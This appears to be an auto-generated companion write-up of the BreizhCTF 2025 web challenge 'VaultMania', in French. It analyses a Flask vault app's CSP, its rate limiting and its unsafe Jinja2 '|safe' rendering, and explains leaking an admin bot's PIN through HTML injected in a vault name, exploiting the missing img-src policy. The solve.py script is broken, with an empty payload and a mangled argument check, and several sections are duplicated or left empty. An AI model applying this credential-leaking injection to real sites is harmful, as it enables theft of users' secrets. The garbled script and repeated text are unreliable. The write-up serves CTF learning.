# VaultMania

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6618FC052D4D6245`
> Repository: BreizhCTF/breizhctf-2025
> Original path: web/vaultmania/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/vaultmania/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Cette application propose un système de coffres forts à la demande, protégés par un PIN. Sur la page principale sont listés les coffres avec les options permettant d'en créer de nouveaux ou déverrouiller les existants : En cliquant sur le bouton déverrouiller il est possible d'ouvrir un coffre en spécifiant le bon PIN avec un paneau numérique : Une fois l'accès au coffre obtenu, une interface permet d'y ajouter/supprimer des entrées :

## Concept

Cette application propose un système de coffres forts à la demande, protégés par un PIN. Sur la page principale sont listés les coffres avec les options permettant d'en créer de nouveaux ou déverrouiller les existants : En cliquant sur le bouton déverrouiller il est possible d'ouvrir un coffre en spécifiant le bon PIN avec un paneau numérique : Une fois l'accès au coffre obtenu, une interface permet d'y ajouter/supprimer des entrées :

## Objective

Reproduce the documented solution for VaultMania and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- CSP
- Rate Limiting
- Rendu non-sécurisé avec Jinja2
- Flag

## Tools

python

## Phases

### analysis: CSP

Une CSP très stricte est en place au niveau du serveur, ce qui limite drastiquement les possibilités d'XSS: app/src/server.py

```py
@app.before_request
def nonce():
    app.jinja_env.globals['nonce'] = token_hex(32)

@app.after_request
def security_headers(response):
    nonce = app.jinja_env.globals['nonce']
    response.headers['Content-Security-Policy'] = f"base-uri 'none'; script-src 'strict-dynamic' 'nonce-{nonce}' 'unsafe-inline' https: http: ; base-uri 'none'; child-src 'none'; connect-src 'self'; font-src 'self'; form-action 'self'; frame-ancestors 'none'; frame-src 'none'; style-src 'nonce-{nonce}'; object-src 'none';"
    return response
```

### analysis: Rate Limiting

L'endpoint /unlock possède une protection contre le brute-force avec un rate-limiting assez strict de 10 requêtes/minute, ce qui empêche de trouver 'par inadvertance' le PIN de quelconque coffre fort. app/src/server.py

```py
limiter = Limiter(
    get_remote_address,
    app=app,
    storage_uri="memory://",
)

# [...]

@app.route('/unlock', methods=['POST'])
@limiter.limit("10 per minute")
def unlock():
    if not request.form['vaultId'] or not request.form['pinCode']:
        flash("Tous les champs sont requis !", "error")
        return redirect(url_for('vaults'))

    if not Vaults.query.filter_by(id=request.form['vaultId']):
        flash("Ce coffre n'existe pas.", "error")
        return redirect(url_for('vaults'))
    
    vault = Vaults.query.get(request.form['vaultId'])

    if not vault.check_pin_code(request.form['pinCode']):
        flash("Code PIN invalide !", "error")
        return redirect(url_for('vaults'))

    login_user(vault)
    flash("Coffre dévérrouillé avec succès", "success")
    return redirect(url_for('vault'))
```

### analysis: Rendu non-sécurisé avec Jinja2

Le moteur de rendu utilisé sur cette application est Jinja2, toutes les entrées utilisateur stockées en base de données sont rendues sans aucune protection à l'aide du mot clé safe ce qui constitue un risque pour la sécurité mais à priori mitigé par la CSP : app/src/templates/vaults.html app/src/templates/vault.html

**Expected:** Vault n°{{ vault.id|safe }}
        {% if vault.is_paying_customer %}
        Premium
        {% endif %}
    
    
        {{ vault.name|safe }}
    

...
Bienvenue propriétaire du coffre n°{{ vault.id|safe }} !
{% if entries %}
{% for entry in entries %}

    
        Entry n°{{ entry.id|safe }}
        Delete
    
    
        {{ entry.entry_type|safe }}
        {{ entry.value|safe }}
        {% if entry.note %}
        {{ entry.note|safe }}
        {% endif %}

### flag_recovery: Flag

Le flag se situe dans le coffre fort de l'administrateur, créé au démarrage de l'application, il est donc nécessaire d'en récupérer l'accès. app/src/lib/database.py

```py
def create_admin_vault():
    if Vaults.query.filter_by(name="My Super Secret Admin Vault").first():
        return
   
    vault = Vaults(name="My Super Secret Admin Vault", is_paying_customer=True)
    vault.set_pin_code(environ.get("VAULT_PIN", "1234"))
    db.session.add(vault)
    db.session.commit()

    admin_vault = Vaults.query.filter_by(name="My Super Secret Admin Vault").first()

    entry = VaultEntries(
        vault_id=admin_vault.id, 
        entry_type="FLAG", value=environ.get("FLAG", "<REDACTED_FLAG>"), 
        note="Well done! You pwned my vault app >:("
    )

    db.session.add(entry)
    db.session.commit()
```

### analysis: Client

Côté client, le panneau numérique permettant de 'taper' son code pin est généré de la façon suivante : app/src/templates/vaults.html Une classe pin-btn est ajoutée à chaque 'bouton' correspondant à un des 10 chiffres du panneau, il y a également l'id correspondant pinX avec X le chiffre qui est ajouté. Afin de correctement récupérer le code PIN, le code JavaScript suivant est en place : app/src/static/js/unlock.js À chaque clique sur un des chiffres, la valeur de celui-ci sera ajoutée à l'input

```js
document.addEventListener("DOMContentLoaded", function () {
    const pinPadButtons = document.querySelectorAll(".pin-btn");
    const pinCodeInput = document.getElementById("pinCode");

    // [...]

    let pin = "";

    // [...]

    pinPadButtons.forEach(button => {
        button.addEventListener("click", function () {
            if (pin.length < 10) { 
                pin += button.innerText;
                updatePinDisplay();
            }
        });
    });

    // [...]

    updatePinDisplay = function () {
        pinCodeInput.value = pin;
    };
});
```

**Expected:** {% for i in range(1, 10) %}
        {{i|safe}}
        {% endfor %}
        ⌫
        0
        Unlock

### analysis: Bot

La page d'accueil de la plateforme précise ceci : L'un des coffres possède cette option, le 'bot' joue ici le rôle du 'gardien' venant déverrouiller ce coffre. bot/src/bot.js Le gardien agit donc parfaitement comme un humain utilisant l'interface utilisateur classique.

```js
async function visit_vault() {
    let url = process.env.VAULTMANIA_URL || "http://vaultmania:8000/vaults";
    let pin = process.env.VAULT_PIN || "1234";
    try {
        console.log(`Launching Puppeteer to visit: ${url}, with PIN: ${pin}`);

        // [..]

        const page = await browser.newPage();
        await page.setViewport({ width: 1920, height: 1080 });

        await page.goto(url, { waitUntil: 'domcontentloaded' });

        await page.waitForSelector("#openUnlockModal");
        await page.click("#openUnlockModal");

        await page.waitForSelector("#unlockVaultModal", { visible: true });

        await page.waitForSelector("#vaultId");
        await page.select("#vaultId", await page.evaluate(() => {
            let select = document.querySelector("#vaultId");
            return select.options.length > 1 ? select.options[1].value : null;
        }));

        for (let digit of pin) {
            await page.click(`#pin${digit}`);
            await new Promise(resolve => setTimeout(resolve, 1000));
        }

        await page.click("#unlockVaultForm button[type=submit]");

        await new Promise(resolve => setTimeout(resolve, 1000));

        await browser.close();
    } catch (error) {
        console.error(`Error visiting ${url}:`, error);
    }
}
```

**Expected:** Nous avons également une offre payante en bêta-test pour le moment avec un système de gardien qui passe vérifier toutes les 2 minutes que rien n'a été volé dans votre coffre (en le dévérouillant avec votre PIN), grâce à un inventaire détaillé qui peut nous être laissé.

### exploitation: Injection HTML et extraction du PIN

Lorsque l'on créé un coffre, il est donc possible dû à l'usage de {{ vault.name|safe }} d'injecter de l'HTML qui ne sera pas traité par Jinja (remplacement des caractères par leur équivalent 'encodé', par exemple : '&' devient '&amp', etc...) et donc rendu comme étant de l'HTML par le navigateur. Quoiqu'il en soit, ici nous n'avons pas besoin d'une XSS pour récupérer le PIN tapé par le gardien. Un élément 'non limité' par la CSP étudiée précedemment est l'absence de politique conçernant img-src.

Documented artifact:

### exploitation: Injection HTML et extraction du PIN (command 2)

Lorsque l'on créé un coffre, il est donc possible dû à l'usage de {{ vault.name|safe }} d'injecter de l'HTML qui ne sera pas traité par Jinja (remplacement des caractères par leur équivalent 'encodé', par exemple : '&' devient '&amp', etc...) et donc rendu comme étant de l'HTML par le navigateur. Quoiqu'il en soit, ici nous n'avons pas besoin d'une XSS pour récupérer le PIN tapé par le gardien. Un élément 'non limité' par la CSP étudiée précedemment est l'absence de politique conçernant img-src.

Documented artifact:

### flag_recovery: Automatisation et flag

Le script solve.py suivant, automatise l'exploitation de la vulnérabilité en créant un vault malveillant : Nous pouvons maintenant ouvrir le vault 1 avec le pin reçu :

```py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Author: Mika

from requests import post
from sys import argv

if len(argv)  ")
    exit()

chall = argv[1]
listener = argv[2]

payload_base = f''
payload_final = ''.join([payload_base.replace('PIN_NUM', str(i)) for i in range(10)])

print(f"[*] Payload:\n {payload_final} \n {'-'*50}")
ans = input("[?] Ready to send payload? (y/n): ")
if ans.lower() != 'y':
    print("[!] Exiting...")
    exit()

print("[*] Sending payload...")
post(chall + '/create', data={'vaultName': payload_final, 'pinCode': '1337'})
```

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `web/vaultmania/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/vaultmania/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
